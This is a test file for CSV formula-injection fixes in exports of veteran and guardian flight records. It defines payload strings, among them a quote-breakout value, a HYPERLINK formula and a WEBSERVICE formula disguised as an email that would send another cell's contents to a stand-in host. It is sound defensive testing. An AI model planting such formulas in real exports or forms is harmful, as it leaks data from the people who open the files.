/**
 * Spreadsheet formula injection in the flight, call-center, and tour-lead
 * CSV exports.
 *
 * The shared row writer must treat record text as text. These tests fail
 * while a stored value that starts with =, +, -, or @, or that contains a
 * raw double quote, is copied into a cell that a spreadsheet will execute
 * or that can break out of its column. They pass when every cell is quoted,
 * embedded quotes are doubled, and a trimmed value that starts with one of
 * those four characters is prefixed with a single quote.
 *
 * The payloads below are data. Nothing in this file is fetched.
 */
import { expect } from 'chai';
import sinon from 'sinon';
import { sampleExportRows } from './fixtures/export-csv-rows.js';
import {
    formatFlightCsv,
    formatCallCenterFollowupCsv,
    formatTourLeadCsv
} from '../models/export_csv.js';
import { VeteranApplication } from '../models/veteran_application.js';
import { GuardianApplication } from '../models/guardian_application.js';
import {
    updateVeteran,
    updateVeteranSeat,
    updateVeteranMailCallNotes,
    updateVeteranMedicalReview,
    updateVeteranApparelNotes
} from '../routes/veterans.js';
import {
    updateGuardianSeat,
    updateGuardianTrainingNotes,
    updateGuardianApparelNotes
} from '../routes/guardians.js';
import {
    exportFlightCsv,
    exportCallCenterFollowUpCsv,
    exportTourLeadCsv
} from '../routes/exports.js';

const FORMULA_PREFIX = /^[=+\-@]/;
const EMAIL_CHECK = /^[^@]+@[^@]+\.[^@]+$/;

const EQUALS_FORMULA = '=1+1';
const PLUS_FORMULA = '+1+1';
const MINUS_FORMULA = '-2+3';
const AT_FORMULA = '@SUM(1+1)';
const QUOTED_FORMULA = '=HYPERLINK("http://example.test/q","x")';
const BREAKOUT = 'aaa","=1+1';
const WHITESPACE_FORMULA = ' \t=1+1 ';
const BENIGN_EMAIL = 'a@b.c';
const BENIGN_NOTE = 'needs a cane';
const WEBSERVICE_EMAIL = '=WEBSERVICE("http://example.test/?q="&D2)&"@x.com"';

const USER = { firstName: 'Pat', lastName: 'Lee' };

function parseCsv(text) {
    const rows = [];
    let row = [];
    let field = '';
    let inQuotes = false;
    for (let index = 0; index < text.length; index += 1) {
        const character = text[index];
        if (inQuotes) {
            if (character === '"') {
                if (text[index + 1] === '"') {
                    field += '"';
                    index += 1;
                } else {
                    inQuotes = false;
                }
            } else {
                field += character;
            }
            continue;
        }
        if (character === '"') {
            inQuotes = true;
        } else if (character === ',') {
            row.push(field);
            field = '';
        } else if (character === '\n') {
            row.push(field);
            rows.push(row);
            row = [];
            field = '';
        } else if (character !== '\r') {
            field += character;
        }
    }
    if (field.length > 0 || row.length > 0) {
        row.push(field);
        rows.push(row);
    }
    return rows;
}

function safeCell(value) {
    const trimmed = String(value).trim();
    if (!trimmed) {
        return '';
    }
    return FORMULA_PREFIX.test(trimmed) ? `'${trimmed}` : trimmed;
}

function columnMap(csv, rowIndex = 1) {
    const rows = parseCsv(csv);
    expect(rows.length).to.be.greaterThan(rowIndex);
    const header = rows[0];
    const data = rows[rowIndex];
    expect(data.length, 'a quote inside a value added or removed a column').to.equal(header.length);
    const map = {};
    header.forEach((name, index) => {
        if (name) {
            map[name] = data[index];
        }
    });
    return map;
}

function expectSafeColumn(csv, column, storedValue, rowIndex = 1) {
    const map = columnMap(csv, rowIndex);
    expect(map, `missing column ${column}`).to.have.property(column);
    const actual = map[column];
    expect(actual, `${column} is still spreadsheet code`).to.not.match(FORMULA_PREFIX);
    expect(actual).to.equal(safeCell(storedValue));
}

function expectNoFormulaCells(csv) {
    const rows = parseCsv(csv);
    rows.slice(1).forEach((row, rowIndex) => {
        expect(row.length, `row ${rowIndex + 1} column count`).to.equal(rows[0].length);
        row.forEach((cell, columnIndex) => {
            expect(cell, `${rows[0][columnIndex] || columnIndex} row ${rowIndex + 1}`).to.not.match(FORMULA_PREFIX);
        });
    });
}

function veteranDoc(overrides = {}) {
    const doc = structuredClone(sampleExportRows('SSHF-Apr2026', ['SSHF-Apr2026', 'Veteran'])[0].doc);
    return mergeDoc(doc, overrides);
}

function guardianDoc(overrides = {}) {
    const doc = veteranDoc(overrides);
    doc._id = 'grd-1';
    doc.type = 'Guardian';
    doc.medical.experience = doc.medical.experience || '';
    doc.veteran = { pairings: [] };
    return doc;
}

function mergeDoc(doc, overrides) {
    for (const [key, value] of Object.entries(overrides)) {
        if (key === '__proto__' || key === 'constructor' || key === 'prototype') {
            throw new Error(`Refusing prototype key ${key}`);
        }
        if (
            value
            && typeof value === 'object'
            && !Array.isArray(value)
            && Object.prototype.hasOwnProperty.call(doc, key)
            && doc[key]
            && typeof doc[key] === 'object'
        ) {
            doc[key] = mergeDoc(doc[key], value);
        } else {
            doc[key] = value;
        }
    }
    return doc;
}

function row(doc, key) {
    return { id: doc._id, key, value: null, doc: structuredClone(doc) };
}

function poisonedVeteran() {
    return veteranDoc({
        address: { email: WEBSERVICE_EMAIL },
        shirt: { size: PLUS_FORMULA },
        flight: {
            seat: MINUS_FORMULA,
            status_note: EQUALS_FORMULA,
            confirmed_by: AT_FORMULA,
            training: EQUALS_FORMULA,
            training_complete: false,
            training_notes: PLUS_FORMULA,
            group: AT_FORMULA
        },
        medical: { review: QUOTED_FORMULA },
        call: { assigned_to: AT_FORMULA, notes: EQUALS_FORMULA, fm_number: PLUS_FORMULA },
        guardian: { name: '=Only' },
        service: { dates: WHITESPACE_FORMULA, activity: QUOTED_FORMULA },
        mail_call: { notes: BREAKOUT, name: EQUALS_FORMULA },
        apparel: { notes: QUOTED_FORMULA, date: PLUS_FORMULA, by: MINUS_FORMULA },
        emerg_contact: { relation: AT_FORMULA, address: { email: EQUALS_FORMULA } },
        alt_contact: { name: PLUS_FORMULA, relation: MINUS_FORMULA },
        homecoming: { destination: AT_FORMULA },
        media_ok: EQUALS_FORMULA
    });
}

function poisonedGuardian() {
    return guardianDoc({
        address: { email: WEBSERVICE_EMAIL },
        flight: {
            seat: EQUALS_FORMULA,
            training: EQUALS_FORMULA,
            training_complete: false,
            training_notes: QUOTED_FORMULA
        },
        medical: { experience: WHITESPACE_FORMULA },
        call: { notes: PLUS_FORMULA },
        apparel: { notes: BREAKOUT },
        emerg_contact: { address: { email: WEBSERVICE_EMAIL } }
    });
}

function validApplicationFields(extra) {
    return {
        type: 'VeteranApp',
        'First-Name': 'Ada',
        'Last-Name': 'Lovelace',
        Street: '1 Main',
        City: 'Dayton',
        County: 'Montgomery',
        State: 'OH',
        Zip: '45402',
        'Primary-Phone': '9375550101',
        'Date-Of-Birth': '05/06/1930',
        Gender: 'Female',
        'Emergency-Contact-Name': 'Pat Lee',
        'Branch-of-Service': 'Army',
        Rank: 'Sgt',
        Conflict: 'Korea',
        ...extra
    };
}

function jsonResponse(body, status = 200) {
    return {
        ok: status >= 200 && status < 300,
        status,
        json: async () => body,
        text: async () => JSON.stringify(body)
    };
}

function requestFor(doc, value) {
    return {
        params: { id: doc._id },
        body: value === undefined ? doc : { value },
        user: USER,
        dbCookie: 'AuthSession=test-cookie',
        query: { flightName: 'SSHF-Apr2026' }
    };
}

async function withFetch(handler, doc, value) {
    let saved = null;
    global.fetch = sinon.stub().callsFake(async (_url, options = {}) => {
        if (options.method === 'PUT') {
            saved = JSON.parse(options.body);
            return jsonResponse({ ok: true, id: saved._id || doc._id, rev: '2-rev' });
        }
        return jsonResponse(structuredClone(doc));
    });
    const res = {
        status: sinon.stub().returnsThis(),
        json: sinon.spy(),
        setHeader: sinon.spy(),
        send: sinon.spy()
    };
    await handler(requestFor(doc, value), res);
    return { res, saved };
}

async function exportSaved(handler, saved, key) {
    global.fetch = sinon.stub().callsFake(async (url) => {
        if (String(url).includes('/_view/flights')) {
            return jsonResponse({
                total_rows: 1,
                offset: 0,
                rows: [{ id: 'flight-1', key: ['2026-04-01', 'SSHF-Apr2026'], value: null }]
            });
        }
        return jsonResponse({
            total_rows: 1,
            offset: 0,
            rows: [row(saved, key)]
        });
    });
    const res = {
        status: sinon.stub().returnsThis(),
        json: sinon.spy(),
        setHeader: sinon.spy(),
        send: sinon.spy()
    };
    await handler({
        query: { flightName: 'SSHF-Apr2026' },
        dbCookie: 'AuthSession=test-cookie'
    }, res);
    expect(res.send.calledOnce, 'export did not send a CSV body').to.be.true;
    expect(res.setHeader.calledWith('Content-Type', 'text/csv')).to.be.true;
    return res.send.firstCall.args[0];
}

describe('CSV formula injection', () => {
    afterEach(() => {
        sinon.restore();
    });

    it('keeps ordinary text, including an email that contains @, as text', () => {
        const doc = veteranDoc({
            address: { email: BENIGN_EMAIL },
            medical: { review: BENIGN_NOTE },
            flight: { seat: '12A' }
        });
        const csv = formatFlightCsv([row(doc, ['SSHF-Apr2026', 'Veteran'])]);
        expectSafeColumn(csv, 'addr_email', BENIGN_EMAIL);
        expectSafeColumn(csv, 'medical_notes_exp', BENIGN_NOTE);
        expectSafeColumn(csv, 'flight_seat', '12A');
    });

    it('neutralizes formula text and embedded quotes in the flight export', () => {
        const doc = poisonedVeteran();
        const csv = formatFlightCsv([row(doc, ['SSHF-Apr2026', 'Veteran'])]);
        expectNoFormulaCells(csv);
        expectSafeColumn(csv, 'medical_notes_exp', QUOTED_FORMULA);
        expectSafeColumn(csv, 'mail_call_notes', BREAKOUT);
        expectSafeColumn(csv, 'apparel_notes', QUOTED_FORMULA);
        expectSafeColumn(csv, 'flight_seat', MINUS_FORMULA);
        expectSafeColumn(csv, 'flight_status_note', EQUALS_FORMULA);
        expectSafeColumn(csv, 'flight_confirmed_by', AT_FORMULA);
        expectSafeColumn(csv, 'flight_training', EQUALS_FORMULA);
        expectSafeColumn(csv, 'flight_training_notes', PLUS_FORMULA);
        expectSafeColumn(csv, 'flight_group', AT_FORMULA);
        expectSafeColumn(csv, 'call_assigned_to', AT_FORMULA);
        expectSafeColumn(csv, 'call_fm_number', PLUS_FORMULA);
        expectSafeColumn(csv, 'service_dates', WHITESPACE_FORMULA);
        expectSafeColumn(csv, 'service_activity', QUOTED_FORMULA.replace(/"/g, "''"));
        expectSafeColumn(csv, 'mail_call_name', EQUALS_FORMULA);
        expectSafeColumn(csv, 'apparel_date', PLUS_FORMULA);
        expectSafeColumn(csv, 'apparel_by', MINUS_FORMULA);
        expectSafeColumn(csv, 'emerg_contact_relation', AT_FORMULA);
        expectSafeColumn(csv, 'emerg_contact_email', EQUALS_FORMULA);
        expectSafeColumn(csv, 'alt_contact_name', PLUS_FORMULA);
        expectSafeColumn(csv, 'alt_contact_relation', MINUS_FORMULA);
        expectSafeColumn(csv, 'homecoming_destination', AT_FORMULA);
        expectSafeColumn(csv, 'media_ok', EQUALS_FORMULA);
        expectSafeColumn(csv, 'addr_email', WEBSERVICE_EMAIL);
        expectSafeColumn(csv, 'shirt_size', PLUS_FORMULA);
        expectSafeColumn(csv, 'pair_last_name', '=Only');
        expect(csv).to.include(`"'${EQUALS_FORMULA}"`);
        expect(csv).to.include('""');
    });

    it('neutralizes guardian text in the flight export', () => {
        const doc = poisonedGuardian();
        const csv = formatFlightCsv([row(doc, ['SSHF-Apr2026', 'Guardian'])]);
        expectNoFormulaCells(csv);
        expectSafeColumn(csv, 'medical_notes_exp', WHITESPACE_FORMULA);
        expectSafeColumn(csv, 'flight_seat', EQUALS_FORMULA);
        expectSafeColumn(csv, 'flight_training', EQUALS_FORMULA);
        expectSafeColumn(csv, 'flight_training_notes', QUOTED_FORMULA);
        expectSafeColumn(csv, 'apparel_notes', BREAKOUT);
        expectSafeColumn(csv, 'addr_email', WEBSERVICE_EMAIL);
        expectSafeColumn(csv, 'emerg_contact_email', WEBSERVICE_EMAIL);
    });

    it('neutralizes formula text in the call-center export', () => {
        const veteran = poisonedVeteran();
        const guardian = poisonedGuardian();
        const csv = formatCallCenterFollowupCsv([
            row(veteran, ['SSHF-Apr2026', 'Veteran']),
            row(guardian, ['SSHF-Apr2026', 'Guardian'])
        ]);
        expectNoFormulaCells(csv);
        expectSafeColumn(csv, 'mail_call_notes', BREAKOUT, 1);
        expectSafeColumn(csv, 'apparel_notes', QUOTED_FORMULA, 1);
        expectSafeColumn(csv, 'call_center_notes', EQUALS_FORMULA, 1);
        expectSafeColumn(csv, 'call_assigned_to', AT_FORMULA, 1);
        expectSafeColumn(csv, 'apparel_date', PLUS_FORMULA, 1);
        expectSafeColumn(csv, 'flight_training', '', 1);
        expectSafeColumn(csv, 'pair_last_name', '=Only', 1);
        expectSafeColumn(csv, 'flight_training', EQUALS_FORMULA, 2);
        expectSafeColumn(csv, 'apparel_notes', BREAKOUT, 2);
        expectSafeColumn(csv, 'call_center_notes', PLUS_FORMULA, 2);
        expectSafeColumn(csv, 'flight_confirmed_by', 'sam', 2);
    });

    it('neutralizes medical notes and seats in the tour-lead export', () => {
        const veteran = poisonedVeteran();
        const guardian = poisonedGuardian();
        const csv = formatTourLeadCsv([
            row(veteran, ['SSHF-Apr2026', 'pair-1']),
            row(guardian, ['SSHF-Apr2026', 'pair-1'])
        ]);
        expectNoFormulaCells(csv);
        expectSafeColumn(csv, 'medical_notes', QUOTED_FORMULA);
        expectSafeColumn(csv, 'vet_seat', MINUS_FORMULA);
        expectSafeColumn(csv, 'grd_seat', EQUALS_FORMULA);
    });

    it('stores a formula from the medical, mail, apparel, and seat patches and still exports it as text', async () => {
        const cases = [
            {
                handler: updateVeteranMedicalReview,
                exportHandler: exportFlightCsv,
                value: QUOTED_FORMULA,
                column: 'medical_notes_exp',
                doc: veteranDoc(),
                key: ['SSHF-Apr2026', 'Veteran']
            },
            {
                handler: updateVeteranMailCallNotes,
                exportHandler: exportCallCenterFollowUpCsv,
                value: BREAKOUT,
                column: 'mail_call_notes',
                doc: veteranDoc(),
                key: ['SSHF-Apr2026', 'Veteran']
            },
            {
                handler: updateVeteranApparelNotes,
                exportHandler: exportFlightCsv,
                value: WHITESPACE_FORMULA,
                column: 'apparel_notes',
                doc: veteranDoc(),
                key: ['SSHF-Apr2026', 'Veteran']
            },
            {
                handler: updateVeteranSeat,
                exportHandler: exportTourLeadCsv,
                value: EQUALS_FORMULA,
                column: 'vet_seat',
                doc: veteranDoc(),
                key: ['SSHF-Apr2026', 'pair-1']
            },
            {
                handler: updateGuardianApparelNotes,
                exportHandler: exportCallCenterFollowUpCsv,
                value: PLUS_FORMULA,
                column: 'apparel_notes',
                doc: guardianDoc(),
                key: ['SSHF-Apr2026', 'Guardian']
            },
            {
                handler: updateGuardianTrainingNotes,
                exportHandler: exportFlightCsv,
                value: QUOTED_FORMULA,
                column: 'flight_training_notes',
                doc: guardianDoc(),
                key: ['SSHF-Apr2026', 'Guardian']
            },
            {
                handler: updateGuardianSeat,
                exportHandler: exportTourLeadCsv,
                value: AT_FORMULA,
                column: 'grd_seat',
                doc: guardianDoc(),
                key: ['SSHF-Apr2026', 'pair-1']
            }
        ];

        const failures = [];
        for (const item of cases) {
            try {
                const { res, saved } = await withFetch(item.handler, item.doc, item.value);
                expect(res.status.called, `${item.column} was rejected`).to.equal(false);
                expect(saved, item.column).to.be.an('object');
                const csv = await exportSaved(item.exportHandler, saved, item.key);
                expectNoFormulaCells(csv);
                expectSafeColumn(csv, item.column, item.value);
            } catch (error) {
                failures.push(`${item.column}: ${error.message}`);
            }
        }
        expect(failures, failures.join('\n')).to.deep.equal([]);
    });

    it('accepts formula text on a full veteran update that passes model validation and exports it as text', async () => {
        const current = veteranDoc({
            address: {
                street: '1 Main',
                city: 'Dayton',
                county: 'Montgomery',
                state: 'OH',
                zip: '45402',
                phone_day: '937-555-0101'
            },
            name: { first: 'Ada', middle: '', last: 'Lovelace', nickname: '' },
            emerg_contact: { name: 'Pat Lee' },
            mail_call: { name: '', address: { phone: '', email: '' } },
            call: { how_heard_about: 'Unknown' },
            apparel: { delivery: 'None', item: 'None' }
        });
        const body = structuredClone(current);
        body.medical.review = QUOTED_FORMULA;
        body.mail_call.notes = BREAKOUT;
        body.apparel.notes = AT_FORMULA;
        body.flight.seat = MINUS_FORMULA;
        body.call.notes = EQUALS_FORMULA;
        body.service.dates = WHITESPACE_FORMULA;

        let savedBody = null;
        global.fetch = sinon.stub().callsFake(async (_url, options = {}) => {
            if (options.method === 'PUT') {
                savedBody = JSON.parse(options.body);
                return jsonResponse({ ok: true, id: current._id, rev: '2-rev' });
            }
            return jsonResponse(structuredClone(current));
        });
        const response = {
            status: sinon.stub().returnsThis(),
            json: sinon.spy(),
            setHeader: sinon.spy(),
            send: sinon.spy()
        };
        await updateVeteran(requestFor(body), response);
        expect(response.status.called, JSON.stringify(response.json.firstCall?.args?.[0])).to.equal(false);
        expect(savedBody.medical.review).to.equal(QUOTED_FORMULA);
        expect(savedBody.mail_call.notes).to.equal(BREAKOUT);
        const csv = await exportSaved(exportFlightCsv, savedBody, ['SSHF-Apr2026', 'Veteran']);
        expectNoFormulaCells(csv);
        expectSafeColumn(csv, 'medical_notes_exp', QUOTED_FORMULA);
        expectSafeColumn(csv, 'mail_call_notes', BREAKOUT);
        expectSafeColumn(csv, 'apparel_notes', AT_FORMULA);
        expectSafeColumn(csv, 'flight_seat', MINUS_FORMULA);
    });

    it('carries an applicant formula through acceptance into the flight export', () => {
        expect(WEBSERVICE_EMAIL).to.match(EMAIL_CHECK);
        const payload = validApplicationFields({
            from_email: WEBSERVICE_EMAIL,
            'Service-Dates': WHITESPACE_FORMULA,
            'Shirt-Size': PLUS_FORMULA,
            'Emergency-Contact-Email': EQUALS_FORMULA
        });
        const application = VeteranApplication.fromIntakePayload(payload);
        const record = application.toVeteran(null, USER);
        expect(() => record.validate()).to.not.throw();
        const doc = record.toJSON();
        doc.flight.id = 'SSHF-Apr2026';
        doc.flight.bus = 'Alpha1';
        doc.guardian.name = 'Mary Jane';
        const csv = formatFlightCsv([row(doc, ['SSHF-Apr2026', 'Veteran'])]);
        expectNoFormulaCells(csv);
        expectSafeColumn(csv, 'addr_email', WEBSERVICE_EMAIL);
        expectSafeColumn(csv, 'service_dates', WHITESPACE_FORMULA);
        expectSafeColumn(csv, 'shirt_size', PLUS_FORMULA);
        expectSafeColumn(csv, 'emerg_contact_email', EQUALS_FORMULA);
    });

    it('carries an applicant email formula on a guardian application into the flight export', () => {
        expect(WEBSERVICE_EMAIL).to.match(EMAIL_CHECK);
        const payload = validApplicationFields({
            type: 'GuardianApp',
            from_email: WEBSERVICE_EMAIL,
            'Emergency-Contact-Email': WEBSERVICE_EMAIL,
            'Veteran-Preference': BENIGN_NOTE
        });
        delete payload.Conflict;
        delete payload.Rank;
        delete payload['Branch-of-Service'];
        const application = GuardianApplication.fromIntakePayload(payload);
        const record = application.toGuardian(null, USER);
        expect(() => record.validate()).to.not.throw();
        const doc = record.toJSON();
        doc.flight.id = 'SSHF-Apr2026';
        doc.flight.bus = 'Alpha1';
        const csv = formatFlightCsv([row(doc, ['SSHF-Apr2026', 'Guardian'])]);
        expectNoFormulaCells(csv);
        expectSafeColumn(csv, 'addr_email', WEBSERVICE_EMAIL);
        expectSafeColumn(csv, 'emerg_contact_email', WEBSERVICE_EMAIL);
    });
});
